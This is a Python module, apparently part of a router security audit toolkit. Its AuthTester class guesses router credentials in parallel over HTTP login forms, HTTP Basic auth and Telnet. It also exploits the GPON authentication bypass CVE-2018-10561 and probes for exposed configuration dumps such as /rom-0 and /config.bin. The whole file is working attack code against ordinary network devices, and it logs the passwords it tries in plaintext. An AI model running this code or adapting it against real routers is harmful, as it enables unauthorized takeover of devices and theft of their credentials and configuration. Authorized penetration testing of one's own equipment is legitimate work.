import logging
import time
import requests
import telnetlib
from concurrent.futures import ThreadPoolExecutor
from bs4 import BeautifulSoup
from urllib.parse import urljoin
from typing import List, Optional, Dict
from router_toolkit.config import Config
from router_toolkit.models import Target, Credential, ScanResult, Exploit

logger = logging.getLogger(__name__)

class AuthTester:
    """Tests credentials and authentication bypass techniques against targets."""

    def __init__(self, target: Target, config: Config):
        """
        Initializes the auth tester with target and configuration.
        
        Args:
            target: The Target object to test against.
            config: Audit configuration parameters.
        """
        self.target = target
        self.config = config
        self.session = requests.Session()
        self.session.timeout = config.timeout
        
        # Configure proxy if provided
        if config.proxy:
            self.session.proxies = {"http": config.proxy, "https": config.proxy}
            
        # Disable SSL warnings for router self-signed certs
        requests.packages.urllib3.disable_warnings()
        self.session.verify = False
        
        protocol = "https" if target.port in [443, 8443] else "http"
        self.base_url = f"{protocol}://{target.ip}:{target.port}"

    def test_http_form_login(self, cred: Credential) -> bool:
        """
        Detects login form fields and attempts a POST login.
        
        Args:
            cred: Credential object to test.
            
        Returns:
            True if login succeeded, False otherwise.
        """
        try:
            logger.debug(f"Testing Form Login: {cred.username}:{cred.password} on {self.target.ip}")
            
            # Fetch login page to detect fields
            response = self.session.get(self.base_url)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')
            
            if not form:
                return False
                
            action = form.get('action', '')
            login_url = urljoin(self.base_url, action)
            
            payload = {}
            for inp in form.find_all('input'):
                name = inp.get('name')
                if not name: continue
                
                type_ = inp.get('type', '').lower()
                if type_ == 'password':
                    payload[name] = cred.password
                elif type_ in ['text', 'email'] or 'user' in name.lower():
                    payload[name] = cred.username
                else:
                    payload[name] = inp.get('value', '')

            # Respect delay between requests
            time.sleep(self.config.delay_between_requests)
            
            post_res = self.session.post(login_url, data=payload)
            
            # Success detection heuristics
            indicators = ['logout', 'dashboard', 'status', 'index.asp', 'index.html']
            if any(ind in post_res.text.lower() for ind in indicators):
                return True
            if post_res.url != login_url and 'login' not in post_res.url.lower():
                return True
                
            return False
        except Exception as e:
            logger.error(f"Form login error on {self.target.ip}: {e}")
            return False

    def test_http_basic_auth(self, cred: Credential) -> bool:
        """Attempts HTTP Basic Authentication."""
        try:
            logger.debug(f"Testing Basic Auth: {cred.username}:{cred.password} on {self.target.ip}")
            response = self.session.get(self.base_url, auth=(cred.username, cred.password))
            return response.status_code == 200
        except Exception as e:
            logger.error(f"Basic auth error on {self.target.ip}: {e}")
            return False

    def test_auth_bypass_cve_2018_10561(self) -> bool:
        """GPON Auth Bypass (CVE-2018-10561)."""
        try:
            bypass_url = f"{self.base_url}/menu.html?images/"
            response = self.session.get(bypass_url)
            indicators = ['system', 'network', 'status', 'wan', 'lan']
            return response.status_code == 200 and any(i in response.text.lower() for i in indicators)
        except Exception:
            return False

    def test_config_disclosure(self) -> Optional[Dict[str, str]]:
        """Checks for accessible configuration files."""
        paths = ["/rom-0", "/config.bin", "/backup.bin", "/cgi-bin/export_config.asp"]
        for path in paths:
            try:
                url = urljoin(self.base_url, path)
                res = self.session.get(url, stream=True)
                if res.status_code == 200 and ('html' not in res.headers.get('Content-Type', '') or len(res.content) > 1000):
                    return {"source": path, "status": "exposed"}
            except Exception:
                continue
        return None

    def test_telnet_login(self, cred: Credential) -> bool:
        """Tests credentials via Telnet."""
        try:
            tn = telnetlib.Telnet(self.target.ip, port=23, timeout=self.config.timeout)
            tn.read_until(b"login: ", timeout=self.config.timeout)
            tn.write(cred.username.encode('ascii') + b"\n")
            tn.read_until(b"Password: ", timeout=self.config.timeout)
            tn.write(cred.password.encode('ascii') + b"\n")
            index, _, _ = tn.expect([b"#", b">", b"$"], timeout=self.config.timeout)
            tn.close()
            return index != -1
        except Exception:
            return False

    def run_all(self, credentials: List[Credential]) -> ScanResult:
        """Orchestrates tests and returns ScanResult."""
        result = ScanResult(target=self.target)
        
        # 1. Bypass
        if self.test_auth_bypass_cve_2018_10561():
            result.exploits_successful.append(Exploit(
                cve_id="CVE-2018-10561", name="GPON Auth Bypass",
                affected_brands=["GPON"], affected_models=["Generic"], success_rate=0.9
            ))

        # 2. Config Disclosure
        if self.test_config_disclosure():
            result.config_dumped = True
            
        # 3. Concurrent Credential Testing
        with ThreadPoolExecutor(max_workers=self.config.max_threads) as executor:
            # We wrap the testing to stop on first success
            futures = []
            for cred in credentials:
                futures.append(executor.submit(self._test_single_cred, cred))
            
            for future in futures:
                found_cred = future.result()
                if found_cred:
                    result.credentials_found.append(found_cred)
                    break # Stop on first success for this target

        return result

    def _test_single_cred(self, cred: Credential) -> Optional[Credential]:
        """Worker for ThreadPoolExecutor."""
        if self.test_http_form_login(cred) or self.test_http_basic_auth(cred):
            return cred
        return None
